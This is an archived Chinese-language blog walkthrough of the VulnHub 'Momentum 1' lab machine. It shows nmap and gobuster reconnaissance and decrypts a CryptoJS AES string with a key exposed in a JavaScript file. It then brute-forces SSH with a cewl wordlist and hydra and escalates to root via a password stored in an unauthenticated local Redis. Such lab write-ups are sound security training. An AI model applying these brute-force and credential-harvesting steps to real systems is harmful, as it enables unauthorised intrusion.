---
title: 渗透学习之 Vulnhub Momentum 1
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/06/15/shen-tou-xue-xi-zhi-vulnhub-momentum-1
published_at: '2026-06-15'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 渗透学习之 Vulnhub Momentum 1 温故而知新，学无止境。 Mom…
license: 版权归原作者所有
content_hash: sha256:c303e2fa3c9b044ae5afed700be376cfb65b8b613b904782fb0c30c3c0c9d4e1
---

> **原文标题**：渗透学习之 Vulnhub Momentum 1
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/06/15/shen-tou-xue-xi-zhi-vulnhub-momentum-1>
> **发布日期**：2026-06-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年6月15日2026年6月15日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# 渗透学习之 Vulnhub Momentum 1

温故而知新，学无止境。

[Momentum: 1 ~ VulnHub](https://www.vulnhub.com/entry/momentum-1,685/#download)

Info: easy / medium

## Nmap扫描和Web渗透分析

查看自己网段：

```bash
ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host noprefixroute
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 00:0c:29:e9:91:16 brd ff:ff:ff:ff:ff:ff
    inet 192.168.98.50/24 brd 192.168.98.255 scope global noprefixroute eth0
       valid_lft forever preferred_lft forever
    inet 192.168.98.128/24 brd 192.168.98.255 scope global secondary dynamic noprefixroute eth0
       valid_lft 1565sec preferred_lft 1565sec
    inet6 fe80::20c:29ff:fee9:9116/64 scope link proto kernel_ll
       valid_lft forever preferred_lft forever
3: docker0: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default
    link/ether 02:42:e1:78:30:9d brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
       valid_lft forever preferred_lft forever
```

`nmap`进行主机探测存活探测

```bash
sudo nmap -sn 10.231.95.197/24

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sn 192.168.98.50/24
[sudo] kali 的密码：
Starting Nmap 7.95 ( https://nmap.org ) at 2026-06-14 12:35 CST
Nmap scan report for 192.168.98.1
Host is up (0.00037s latency).
MAC Address: 00:50:56:C0:00:08 (VMware)
Nmap scan report for 192.168.98.2
Host is up (0.00018s latency).
MAC Address: 00:50:56:F3:40:B0 (VMware)
Nmap scan report for 192.168.98.133
Host is up (0.00057s latency).
MAC Address: 00:0C:29:DC:48:02 (VMware)
Nmap scan report for 192.168.98.254
Host is up (0.00021s latency).
MAC Address: 00:50:56:F2:35:20 (VMware)
Nmap scan report for 192.168.98.50
Host is up.
Nmap scan report for 192.168.98.128
Host is up.
Nmap done: 256 IP addresses (6 hosts up) scanned in 2.07 seconds
```

存活主机是`192.168.98.133`

创建文件夹用来存储扫描结果：

```bahs
mkdir nmap_output
```

对存活主机进行端口和服务探测扫描：

```bash
sudo nmap --min-rate 10000 -p- 192.168.98.133 -oA nmap_output/ports
```

`--min-rate`是最小速率，`-p-`指定扫描`ip`,`-oA`扫描结果全格式输出

```bash
sudo nmap --min-rate 10000 -p- 192.168.98.133 -oA nmap_output/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2026-06-14 12:36 CST
Nmap scan report for 192.168.98.133
Host is up (0.00026s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 00:0C:29:DC:48:02 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 5.52 seconds
```

得知22和80端口开放，下面进行服务脚本扫描：

```bash
sudo nmap -sT -sC -sV -O -p 22,80 192.168.98.133 -oA nmap_output/detail
```

`-sT`指定稳定的TCP协议，`-sC`使用默认脚本，`-sV`识别网页服务版本，`-O`是被操作系统版本，`-oA`全格式输出保存

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sC -sV -O -p 22,80 192.168.98.133 -oA nmap_output/detail
Starting Nmap 7.95 ( https://nmap.org ) at 2026-06-14 12:45 CST
Nmap scan report for 192.168.98.133
Host is up (0.00088s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 5c:8e:2c:cc:c1:b0:3e:7c:0e:22:34:d8:60:31:4e:62 (RSA)
|   256 81:fd:c6:4c:5a:50:0a:27:ea:83:38:64:b9:8b:bd:c1 (ECDSA)
|_  256 c1:8f:87:c1:52:09:27:60:5f:2e:2d:e0:08:03:72:c8 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Momentum | Index
|_http-server-header: Apache/2.4.38 (Debian)
MAC Address: 00:0C:29:DC:48:02 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.43 seconds
```

udp常见100个端口扫描：

```bash
sudo nmap -sU --top-ports 100 192.168.98.133 -oA nmap_output/udp
```

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sC -sV -O -p 22,80 192.168.98.133 -oA nmap_output/detail
Starting Nmap 7.95 ( https://nmap.org ) at 2026-06-14 12:45 CST
Nmap scan report for 192.168.98.133
Host is up (0.00088s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 5c:8e:2c:cc:c1:b0:3e:7c:0e:22:34:d8:60:31:4e:62 (RSA)
|   256 81:fd:c6:4c:5a:50:0a:27:ea:83:38:64:b9:8b:bd:c1 (ECDSA)
|_  256 c1:8f:87:c1:52:09:27:60:5f:2e:2d:e0:08:03:72:c8 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Momentum | Index
|_http-server-header: Apache/2.4.38 (Debian)
MAC Address: 00:0C:29:DC:48:02 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.43 seconds
```

漏洞脚本扫描：

```bash
sudo nmap --script=vuln -p 22,80 192.168.98.133 -oA namp_output/vuln
```

```bash
──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sU --top-ports 100 192.168.98.133 -oA nmap_output/udp
Starting Nmap 7.95 ( https://nmap.org ) at 2026-06-14 12:47 CST
Nmap scan report for 192.168.98.133
Host is up (0.00062s latency).
Not shown: 99 closed udp ports (port-unreach)
PORT   STATE         SERVICE
68/udp open|filtered dhcpc
MAC Address: 00:0C:29:DC:48:02 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 98.91 seconds
```

因为信息有限，tcp和udp扫描和漏洞脚本扫描都没有有效的信息。就只知道是Debian。

![image-20260614143247000](./images/02.webp)

看一眼前端。前端展示了四幅雕像，从源码当中得知

第一幅图片的雕像名称是：demon

顺着分别就是：angel，visor，。。。

## Gobuster目录扫描

下面进行目录扫描：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ gobuster dir -u http://192.168.98.133 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x php,rar,jsp,html,js,css -db -rua
===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.98.133
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              Mozilla/5.0 (X11; U; Linux i686; en-US; rv:1.9.0.11) Gecko/2009060310 Linux Mint/6 (Felicia) Firefox/3.0.11
[+] Extensions:              php,rar,jsp,html,js,css
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/index.html           (Status: 200) [Size: 2001]
/img                  (Status: 301) [Size: 314] [--> http://192.168.98.133/img/]
/css                  (Status: 301) [Size: 314] [--> http://192.168.98.133/css/]
/manual               (Status: 301) [Size: 317] [--> http://192.168.98.133/manual/]
/js                   (Status: 301) [Size: 313] [--> http://192.168.98.133/js/]
/server-status        (Status: 403) [Size: 279]
Progress: 1543935 / 1543935 (100.00%)
===============================================================
Finished
===============================================================
```

只爆出了几个阿帕奇的正常服务路由，只能一个一个看，去探索有效信息。

在mian.js里发现.php：

```js
function viewDetails(str) {

  window.location.href = "opus-details.php?id="+str;
}

/*
var CryptoJS = require("crypto-js");
var decrypted = CryptoJS.AES.decrypt(encrypted, "SecretPassphraseMomentum");
console.log(decrypted.toString(CryptoJS.enc.Utf8));
*/
```

```bash
opus-details.php?id=
```

![image-20260614182624578](./images/03.webp)

信息太少了，抓了一下包。

## CryptoJs.AES解密

![image-20260614205156475](./images/04.webp)

```bash
U2FsdGVkX193yTOKOucUbHeDp1Wxd5r7YkoM8daRtj0rjABqGuQ6Mx28N1VbBSZt
```

在mian.js当中得知：

```bash
var decrypted = CryptoJS.AES.decrypt(encrypted, "SecretPassphraseMomentum");
```

```js
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>AES</title>
    <script src="https://cdn.bootcdn.net/ajax/libs/crypto-js/4.2.0/crypto-js.min.js"></script>
</head>
<body>
    <h3>解密后的明文：</h3>
    <div id="resultBox" style="padding: 12px; border: 1px solid #ccc; font-size: 16px;"></div>

    <script>
        const encrypted = "U2FsdGVkX193yTOKOucUbHeDp1Wxd5r7YkoM8daRtj0rjABqGuQ6Mx28N1VbBSZt";
        const key = "SecretPassphraseMomentum";
        try {
            const decrypted = CryptoJS.AES.decrypt(encrypted, key);
            const plainText = decrypted.toString(CryptoJS.enc.Utf8);
            document.getElementById('resultBox').innerText = plainText;
        } catch (e) {
            document.getElementById('resultBox').innerText = '解密失败，密钥错误或密文损坏';
        }
    </script>
</body>
</html>
```

得到明文：`auxerre-alienum##`

## 字典攻击

到这里80 端口已经没有更有效的信息了，回顾nmap的扫描，22端口有个ssh。

cewl工具能自动化提起网页关键词，然后生成字典，这方便我们构造有用的字典。尝试使用字典去爆破ssh链接密码。

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ cewl -u 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0' -w usr.dict http://192.168.98.133
CeWL 6.2.1 (More Fixes) Robin Wood ([email protected]) (https://digi.ninja/)
```

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ cat usr.dict
lightbox
container
hidden
with
CSS
prev
next
Momentum
Index
Castles
fall
from
inside
```

删除一眼看起来不可能的词：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ cat usr.dict
lightbox
prev
next
Momentum
Castles
fall
from
insi
```

追加一下我们爆破的明文字符和网页的四个雕塑的名称：

```bash
cat >>usr.dict <<'EOF'

┌──(kali㉿kali)-[~/Desktop]
└─$ cat >>usr.dict<<'EOF'
heredoc> auxerre-alienum##
heredoc> auxerre
heredoc> alienum##
heredoc> auxerre-alienum
heredoc> alienum
heredoc> EOF

┌──(kali㉿kali)-[~/Desktop]
└─$ cat >>usr.dict<<'EOF'
heredoc> demon
heredoc> angel
heredoc> guard
heredoc> visor
heredoc> EOF
```

复制一下，作为密码字典：

```bash
cp usr.dict pwd.dict
mv usr.dict pwd.dict
```

进行爆破

```bash
hydra -L usr.dict -P pwd.dict 192.168.98.133 ssh -V
```

![image-20260614215923076](./images/05.webp)

账户：`auxerre`

密码:`auxerre-alienum##`

```bash
sshpass -p 'auxerre-alienum##' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null [email protected]
```

![image-20260614220705076](./images/06.webp)

成功！

## 立足定点时刻

```bash
auxerre@Momentum:~$ whoami
auxerre
auxerre@Momentum:~$ uname -a
Linux Momentum 4.19.0-16-amd64 #1 SMP Debian 4.19.181-1 (2021-03-19) x86_64 GNU/Linux
auxerre@Momentum:~$ ls -la
total 28
drwxr-xr-x 3 auxerre auxerre 4096 Apr 22  2021 .
drwxr-xr-x 3 root    root    4096 Apr 19  2021 ..
-rw------- 1 auxerre auxerre    0 Apr 22  2021 .bash_history
-rw-r--r-- 1 auxerre auxerre  220 Apr 19  2021 .bash_logout
-rw-r--r-- 1 auxerre auxerre 3526 Apr 19  2021 .bashrc
-rw-r--r-- 1 auxerre auxerre  807 Apr 19  2021 .profile
drwx------ 2 auxerre auxerre 4096 Apr 21  2021 .ssh
-rwx------ 1 auxerre auxerre  146 Apr 22  2021 user.txt
auxerre@Momentum:~$ cat usr.txt
cat: usr.txt: No such file or directory
auxerre@Momentum:~$ cat user.txt
[ Momentum - User Owned ]
---------------------------------------
flag : 84157165c30ad34d18945b647ec7f647
---------------------------------------
auxerre@Momentum:~$
```

查看有无自动任务：

“`bash’
cat /etc/crontab

re@Momentum:~$ cat /etc/crontab

# /etc/crontab: system-wide crontab

# Unlike any other crontab you don’t have to run the `crontab’

# command to install the new version when you edit this file

# and files in /etc/cron.d. These files also have username fields,

# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# Example of job definition:

# .—————- minute (0 – 59)

# | .————- hour (0 – 23)

# | | .———- day of month (1 – 31)

# | | | .——- month (1 – 12) OR jan,feb,mar,apr …

# | | | | .—- day of week (0 – 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat

# | | | | |

# * * * * * user-name command to be executed

17 * * * * root cd / && run-parts –report /etc/cron.hourly
25 6 * * * root test -x /usr/sbin/anacron || ( cd / && run-parts –report /etc/cron.daily )
47 6 * * 7 root test -x /usr/sbin/anacron || ( cd / && run-parts –report /etc/cron.weekly )
52 6 1 * * root test -x /usr/sbin/anacron || ( cd / && run-parts –report /etc/cron.monthly )

#

````
并没有

看一下有su的执行文件

```bash
find  / -type f -perm -4000 2>/dev/null

e@Momentum:~$ find  / -type f -perm -4000 2>/dev/null
/usr/bin/mount
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/su
/usr/bin/umount
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/newgrp
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
auxerre@Momentum:~$
````

都是正常的系统su文件。

```bash
auxerre@Momentum:~$ find / \( -path /proc -o -path /sys \) -prune -o -writable -type f -print 2>/dev/null
/home/auxerre/.ssh/id_rsa
/home/auxerre/.ssh/id_rsa.pub
/home/auxerre/.profile
/home/auxerre/.bashrc
/home/auxerre/.bash_history
/home/auxerre/.bash_logout
/home/auxerre/user.txt
```

也是正常的系统su文件。

```bash
ss -tulnp
```

`t`显示`tcp`协议的连接，`u`就是`udp`,`l`是listen，列出监听状态的套接字；`n`以数字形式显示端口，不进行指纹识别和域名识别；`p`显示相关进程信息。

```bash
auxerre@Momentum:~$ ss -tulnp
Netid                        State                         Recv-Q                         Send-Q                                                 Local Address:Port                                                 Peer Address:Port
udp                          UNCONN                        0                              0                                                            0.0.0.0:68                                                        0.0.0.0:*
tcp                          LISTEN                        0                              128                                                        127.0.0.1:6379                                                      0.0.0.0:*
tcp                          LISTEN                        0                              128                                                          0.0.0.0:22                                                        0.0.0.0:*
tcp                          LISTEN                        0                              128                                                            [::1]:6379                                                         [::]:*
tcp                          LISTEN                        0                              128                                                                *:80                                                              *:*
tcp                          LISTEN                        0                              128                                                             [::]:22                                                           [::]:*
auxerre@Momentum:~$
```

看到6379端口`127.0.0.1:6379`

查询一下得知是：

```bash
6379端口是Redis数据库的默认通信端口，用于客户端与Redis服务器之间进行数据交互。Redis是一种高性能的键值对内存数据库，常用于缓存、消息队列、实时数据分析等场景。
```

Redis数据库可以直接用自带的工具`redis-cli`本地链接：

```bash
auxerre@Momentum:~$ redis-cli
127.0.0.1:6379> help
redis-cli 5.0.3
To get help about Redis commands type:
      "help @<group>" to get a list of commands in <group>
      "help <command>" for help on <command>
      "help <tab>" to get a list of possible help topics
      "quit" to exit

To set redis-cli preferences:
      ":set hints" enable online hints
      ":set nohints" disable online hints
Set your preferences in ~/.redisclirc
127.0.0.1:6379>
```

```bash
127.0.0.1:6379> KEYS *
1) "rootpass"
127.0.0.1:6379> GET rootpass
"m0mentum-al1enum##"
127.0.0.1:6379> quit
auxerre@Momentum:~$ root
-bash: root: command not found
auxerre@Momentum:~$ su root
Password:
root@Momentum:/home/auxerre# ls -la
total 36
drwxr-xr-x 3 auxerre auxerre 4096 Jun 14 11:47 .
drwxr-xr-x 3 root    root    4096 Apr 19  2021 ..
-rw------- 1 auxerre auxerre    0 Apr 22  2021 .bash_history
-rw-r--r-- 1 auxerre auxerre  220 Apr 19  2021 .bash_logout
-rw-r--r-- 1 auxerre auxerre 3526 Apr 19  2021 .bashrc
-rw-r--r-- 1 auxerre auxerre   66 Jun 14 10:40 help
-rw-r--r-- 1 auxerre auxerre  807 Apr 19  2021 .profile
-rw------- 1 auxerre auxerre   68 Jun 14 11:51 .rediscli_history
drwx------ 2 auxerre auxerre 4096 Apr 21  2021 .ssh
-rwx------ 1 auxerre auxerre  146 Apr 22  2021 user.txt
root@Momentum:/home/auxerre# cd /root
root@Momentum:~# ls -la
total 24
drwx------  3 root root 4096 Apr 22  2021 .
drwxr-xr-x 18 root root 4096 Apr 19  2021 ..
-rw-------  1 root root    0 Apr 22  2021 .bash_history
-rw-r--r--  1 root root  570 Jan 31  2010 .bashrc
drwxr-xr-x  3 root root 4096 Apr 21  2021 .local
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rwx------  1 root root  162 Apr 22  2021 root.txt
root@Momentum:~# cat root.txt
[ Momentum - Rooted ]
---------------------------------------
Flag : 658ff660fdac0b079ea78238e5996e40
---------------------------------------
by alienum with <3

root@Momentum:~#
```

查询语句可以直接用互联网查询，这边查询到rootpass，然后得到之后拿去登录su root，拿到root，直接去root的目录，看到root.txt.

## 总结

这个靶机总体上很有趣，适合新手。收获蛮多。一开始想直接copyfail直接提权root，因为这台靶机有python，理论是可行的。

[渗透学习之 Vulnhub Momentum 1](https://grrchmy.cn/2026/06/15/shen-tou-xue-xi-zhi-vulnhub-momentum-1/)
<https://grrchmy.cn/2026/06/15/shen-tou-xue-xi-zhi-vulnhub-momentum-1/>

作者
:   清屿

发布于
:   2026年6月15日

更新于
:   2026年6月15日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#VulnHub](https://grrchmy.cn/tag/vulnhub/)
